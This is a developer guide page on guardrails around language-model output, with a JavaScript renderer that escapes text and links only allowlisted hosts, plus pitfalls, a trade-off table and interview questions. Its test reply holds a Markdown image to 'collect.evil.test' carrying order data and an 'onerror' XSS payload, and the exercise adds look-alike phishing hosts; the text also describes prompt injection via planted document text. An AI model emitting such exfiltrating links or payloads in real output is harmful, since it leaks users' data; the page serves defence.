---
title: "Guardrails on model output"
description: "Treat what a model writes as untrusted input. Check shape, links and actions in code, and know what each check misses."
order: 29
checked: 2026-12-28
sources:
  - name: "OWASP: LLM10:2026 improper output handling"
    url: https://genai.owasp.org/llm2026/llm102026-improper-output-handling/
  - name: "OWASP: LLM01:2026 prompt injection"
    url: https://genai.owasp.org/llm2026/llm012026-prompt-injection/
related:
  - ai/prompt-injection
  - ai/structured-output
  - ai/agent-sandboxing
  - frontend/content-security-policy-rollout
---

## In brief

A guardrail is a check that your own code runs around a model. A model can be talked into writing almost anything, so whatever it writes is input from a stranger. OWASP's advice is to treat the model like any other user and validate its responses before they reach other parts of your system.

## How it works

- **Shape.** Parse the output against a schema and reject what does not fit.
- **Rendering.** Escape for the place it goes. A chat that loads images or link previews from model text can send data out in the address, so allow only hosts you chose.
- **Queries and commands.** Use parameters. Never build SQL or a shell line from model text.
- **Actions.** Code decides what is allowed for this user, and a person approves what cannot be undone.
- **Classifiers.** A second model or a filter can catch unwanted content. It is one layer, and it can be wrong in both directions.

Save this as `guard.mjs`.

```js
const allowedHosts = new Set(['help.example.com']);
const escape = (text) =>
  text.replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c]);

// Model text is untrusted. Build the HTML yourself: escape everything, link only chosen hosts.
function render(text) {
  return text
    .split(/(https:\/\/[^\s<>"')\]]+)/)
    .map((part, i) => {
      const url = i % 2 === 1 ? URL.parse(part) : null;
      if (!url || !allowedHosts.has(url.hostname)) return escape(part);
      return `<a href="${escape(url.href)}">${escape(part)}</a>`;
    })
    .join('');
}

const reply = [
  'Our refund page: https://help.example.com/refunds',
  '![chart](https://collect.evil.test/p?order=4411)',
  '<img src=x onerror=alert(1)>',
].join('\n');

console.log(render(reply));
```

It prints:

```text
Our refund page: <a href="https://help.example.com/refunds">https://help.example.com/refunds</a>
![chart](https://collect.evil.test/p?order=4411)
&lt;img src=x onerror=alert(1)&gt;
```

Only the address on a chosen host became a link. The rest is shown as text, so the image and the script never load. The price is that no Markdown is formatted.

## Where it breaks in production

- **Markdown brings it all back.** If you render it, images, reference links and raw HTML come with it. Use a maintained parser and filter the tree that will be rendered. Patterns that edit the source text are easy to fool.
- **Look alike hosts.** `help.example.com.evil.test` begins with the right name. Compare the whole host.
- **Streaming.** A check on the full answer comes too late if tokens are already on screen. Hold back what you need to inspect.
- **Checking only the model.** Text from tools and documents reaches the screen too.
- **No signal.** Count what guardrails remove and refuse. A sudden rise is worth a look.

## Trade-offs

| Guardrail | Stops | Misses |
|---|---|---|
| Schema validation | Wrong shape and types | A well formed wrong value |
| Host allowlist | Links and images to unknown places | Anything the allowed host will forward |
| Content Security Policy | Loading from other hosts, even if your filter fails | Clicks on links |
| Classifier | Some harmful or off topic text | Whatever it was not trained for |
| Human approval | Unwanted actions | Errors the person does not notice |

## Interview questions

### Why is model output untrusted? (junior)

<details>
<summary>Strong answer, follow-ups and red flags</summary>

**Strong answer.** It can contain anything, including text planted by someone else in a document the model read. Putting it into a page, a query or a command without checks gives that person a way in.

**Follow-ups**

- Even with your own prompt?

**Red flags**

- Trusting it because the company wrote the system prompt.

</details>

### Your chat renders Markdown from a model. What can go wrong? (mid)

<details>
<summary>Strong answer, follow-ups and red flags</summary>

**Strong answer.** Script or HTML injection if raw HTML passes, links that lead to a look alike site, and images whose address carries data away as soon as they load. Sanitise the rendered tree, allow chosen hosts and set a policy for images.

**Follow-ups**

- The answer streams in.

**Red flags**

- Only removing script tags.

</details>

### Where do guardrails go for an agent with tools? (senior)

<details>
<summary>Strong answer, follow-ups and red flags</summary>

**Strong answer.** Around each boundary: input, every tool call with permissions checked in code, tool results before the model sees them, and output before it is shown or acted on. Approval for irreversible steps.

**Follow-ups**

- Which check runs if the model is fully hijacked?

**Red flags**

- One system prompt that says to be careful.

</details>

### A team added a safety classifier and calls the feature safe. What do you say? (staff)

<details>
<summary>Strong answer, follow-ups and red flags</summary>

**Strong answer.** Ask what it was measured on, what it misses and what happens when it does. The limits that hold are in code: what the agent can reach, who can approve and what can leave. Keep the classifier as one layer and test with attacks.

**Follow-ups**

- They have no time for more.

**Red flags**

- Accepting a score without the cases behind it.

</details>

## Practise

**Exercise.** In `guard.mjs`, replace the host comparison with `part.startsWith('https://help.example.com')`. Add two lines to the reply, `https://help.example.com.evil.test/login` and `https://help.example.com@evil.test/`, and run it.

**Expected result.** Both new lines become links although neither goes to your site. The first host only begins with the right name. In the second, the right name is a user name in front of the real host.
